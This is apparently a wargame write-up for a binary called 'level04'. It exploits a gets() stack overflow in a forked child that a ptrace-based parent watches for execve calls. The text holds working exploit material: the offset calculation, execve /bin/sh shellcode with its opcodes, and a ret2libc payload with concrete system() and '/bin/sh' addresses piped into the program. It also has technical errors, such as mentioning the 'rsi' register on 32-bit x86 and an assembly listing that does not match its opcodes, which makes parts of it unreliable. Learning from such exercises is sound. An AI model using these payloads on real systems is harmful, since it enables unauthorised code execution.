
I run the program with ./level04

```bash
./level04 
Give me some shellcode, k
hi
child is exiting..
```

oh this is look special, i need to pass shellcode to exec "/bin/sh"
i dont thought it that simple

i check the exec file security:

```bash
checksec --file level04 
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      FILE
Partial RELRO   No canary found   NX disabled   No PIE          No RPATH   No RUNPATH   level04
```

NX disabled that's mean i can exec shellcode.

but what happen behind the sine , what happen to my input?

i use gdb to find program functions :

```bash
echo 'info functions' | gdb level04

0x0804845c  _init
0x080484a0  fflush
0x080484a0  fflush@plt
0x080484b0  gets
0x080484b0  gets@plt
0x080484c0  getchar
0x080484c0  getchar@plt
0x080484d0  signal
0x080484d0  signal@plt
0x080484e0  alarm
0x080484e0  alarm@plt
0x080484f0  wait
0x080484f0  wait@plt
0x08048500  puts
0x08048500  puts@plt
0x08048510  __gmon_start__
0x08048510  __gmon_start__@plt
0x08048520  kill
0x08048520  kill@plt
0x08048530  __libc_start_main
0x08048530  __libc_start_main@plt
0x08048540  prctl
0x08048540  prctl@plt
0x08048550  fork
0x08048550  fork@plt
0x08048560  __isoc99_scanf
0x08048560  __isoc99_scanf@plt
0x08048570  ptrace
0x08048570  ptrace@plt
0x08048580  _start
0x080485b0  __do_global_dtors_aux
0x08048610  frame_dummy
0x08048634  clear_stdin
0x08048657  get_unum
0x0804868f  prog_timeout
0x080486a0  enable_timeout_cons
0x080486c8  main
...
(gdb) quit
```

i disassemble the main:

i found there is a fork() function

```asm
    0x080486d6 <+14>:	call   0x8048550 <fork@plt>
```

with some functions that is call inside child process code  

```asm
    0x08048713 <+75>:	movl   $0x1,0x4(%esp)
    0x0804871b <+83>:	movl   $0x1,(%esp)
    0x08048722 <+90>:	call   0x8048540 <prctl@plt>
    0x08048727 <+95>:	movl   $0x0,0xc(%esp)
    0x0804872f <+103>:	movl   $0x0,0x8(%esp)
    0x08048737 <+111>:	movl   $0x0,0x4(%esp)
    0x0804873f <+119>:	movl   $0x0,(%esp)
    0x08048746 <+126>:	call   0x8048570 <ptrace@plt>
```

Here is the breakdown of exactly what those two system calls are doing in this program.

```c
prctl(1, 1);
ptrace(0, 0, 0, 0);
```

prctl :
    Setting up a "safety net" to ensure the child process dies if the parent process terminates unexpectedly.
    This tells the Linux kernel: "If my parent process dies for any reason, 
    automatically send me a SIGHUP (Signal Hang Up) to terminate me immediately." 
    This prevents the child process from becoming an unmonitored "zombie" process running in the background if the parent crashes.

ptrace :
    Allowing the parent process to completely control, monitor,
    and inspect the child process at the kernel level.
    The child explicitly tells the kernel: "I want my parent to trace me." From this point forward,
    every time the child receives a signal or triggers a system call (via int 0x80),
    the kernel will automatically pause the child and hand control over to the parent.

```txt
+---------------------------------------+
|            PARENT PROCESS             |
|  Acts as a controler using ptrace()   | <----+
+---------------------------------------+      |
                    |                          | Monitors every
                    | Spawns Child             | System Call
                    v                          |
+---------------------------------------+      |
|             CHILD PROCESS             |      |
|   Bound to parent via prctl()         | -----+
|                                       |
+---------------------------------------+
```

after that the child read from stdin and set input to a buffer reserved in stack :

```asm
   0x08048757 <+143>:	lea    0x20(%esp),%eax
   0x0804875b <+147>:	mov    %eax,(%esp)
   0x0804875e <+150>:	call   0x80484b0 <gets@plt>
```

this is the exploit , because gets read user input until new line, so we can overirde rsi register and control child execution

i try to override retrun address to a shellcode in my input for exec "/bin/sh" using execve();

i need at first to find how many bytes to override child return address

The total stack space allocated for main is:
```asm
sub    $0xb0, %esp ; (176 in decimal) bytes
```

From the disassembly, the buffer address is loaded for gets() at:
```asm
lea    0x20(%esp),%eax; (32 in decimal) bytes
mov    %eax,(%esp)
call   0x80484b0 <gets@plt>
```

plus the 4 bytes of ebp

and there is an extra 8 bytes account for compiler-generated stack alignment padding (and $0xfffffff0, %esp) used to align the stack to a 16-byte boundary.

so i need 176 - 32 + 4 + 8 = 156

i develp the "system("/bin/sh")" code with assembly

```asm
section .text
global _start

_start:
    push 0x68732f2f      ; "//sh"
    push 0x6e69622f      ; "/bin"
    
    mov ebx, esp
    
    push eax             ; Push NULL pointer for the envp[] array.
    push ebx             ; Push the pointer to "/bin//sh" for the argv[] array.
    mov ecx, esp         ; ECX points to the argv[] array ([pointer, NULL]).
    
    xor edx, edx         ; EDX = NULL (envp).
    
    mov al, 11           ; Set EAX to 11 (0x0b), which is sys_execve index.
    int 0x80
```

so by converting this asm code to opcode i get:

```bash
root@4145a692ab8d:/# nasm -f elf32 assem.asm
root@4145a692ab8d:/# ld -m elf_i386 assem.o -o out
root@4145a692ab8d:/# for i in $(objdump -d out | grep '^ ' | cut -f2); do echo -n '\x'$i; done; echo
\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\xb0\x0b\xcd\x80
```

```bash
python -c 'print "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\xb0\x0b\xcd\x80" + "A"*133 + "\x20\xf6\xff\xbf"' | ./level04
```

but this solution doesnt work :

because in parent code i found there is a Check in parent side, if the child is attempting system call 11 (sys_execve / 0xb) kill it instantly

```asm
    movl   $0x0,0xc(%esp)
    movl   $0x2c,0x8(%esp)
    mov    0xac(%esp),%eax
    mov    %eax,0x4(%esp)
    movl   $0x3,(%esp)
    call   0x8048570 <ptrace@plt>
    mov    %eax,0xa8(%esp)
    cmpl   $0xb,0xa8(%esp)
    jne    0x8048768 <main+160>
    movl   $0x8048931,(%esp)
    call   0x8048500 <puts@plt>
    movl   $0x9,0x4(%esp)
    mov    0xac(%esp),%eax
    mov    %eax,(%esp)
    call   0x8048520 <kill@plt>
```

i try to use a Return-to-libc (Ret2Libc) attack,
which relies entirely on code already loaded inside the standard C library (libc).

so i need to search about system() address , and if there is a var with "/bin/sh"
to exec system("/bin/sh")

```bash
(gdb) b main
Breakpoint 1 at 0x80486cd
(gdb) run
Starting program: /home/users/level04/level04 

Breakpoint 1, 0x080486cd in main ()
(gdb) p system
$1 = {<text variable, no debug info>} 0xf7e6aed0 <system>
(gdb) find &system, +9999999, "/bin/sh"
0xf7f897ec
warning: Unable to access target memory at 0xf7fd3b74, halting search.
1 pattern found.
```

so i can now pass "/bin/sh" addr as parrameter to system func by push it on stack,
this is how the stack must be after calling system function

```txt
Address       Value                 Description
+------------|--------------------|------------------------------------+
| 0xbffff6cc | \xec\x97\xf8\xf7   | Argument 1: Pointer to "/bin/sh"   |
+------------|--------------------|------------------------------------+
| 0xbffff6c8 | AAAA               | Dummy Return Address (for exit)    |
+------------|--------------------|------------------------------------+
| 0xbffff6c4 | \xd0\xae\xe6\xf7   | Old EIP (Context inside system())  |
+------------|--------------------|------------------------------------+
| 0xbffff6c0 | [Saved EBP]        | New Stack Top: system()'s own EBP  | <--- Current ESP & EBP
+------------|---------------------------------------------------------+
| .......... |                local system vars                        |
+------------|---------------------------------------------------------+
```

so the exploit cmd line will be:

```bash
(python -c 'print "A" * 156 + system_address + ebp + "/bin/sh"_adress'; cat) | ./level04
```

```bash
(python -c 'print "A" * 156 + "\xd0\xae\xe6\xf7" + "AAAA" + "\xec\x97\xf8\xf7"'; cat) | ./level04
```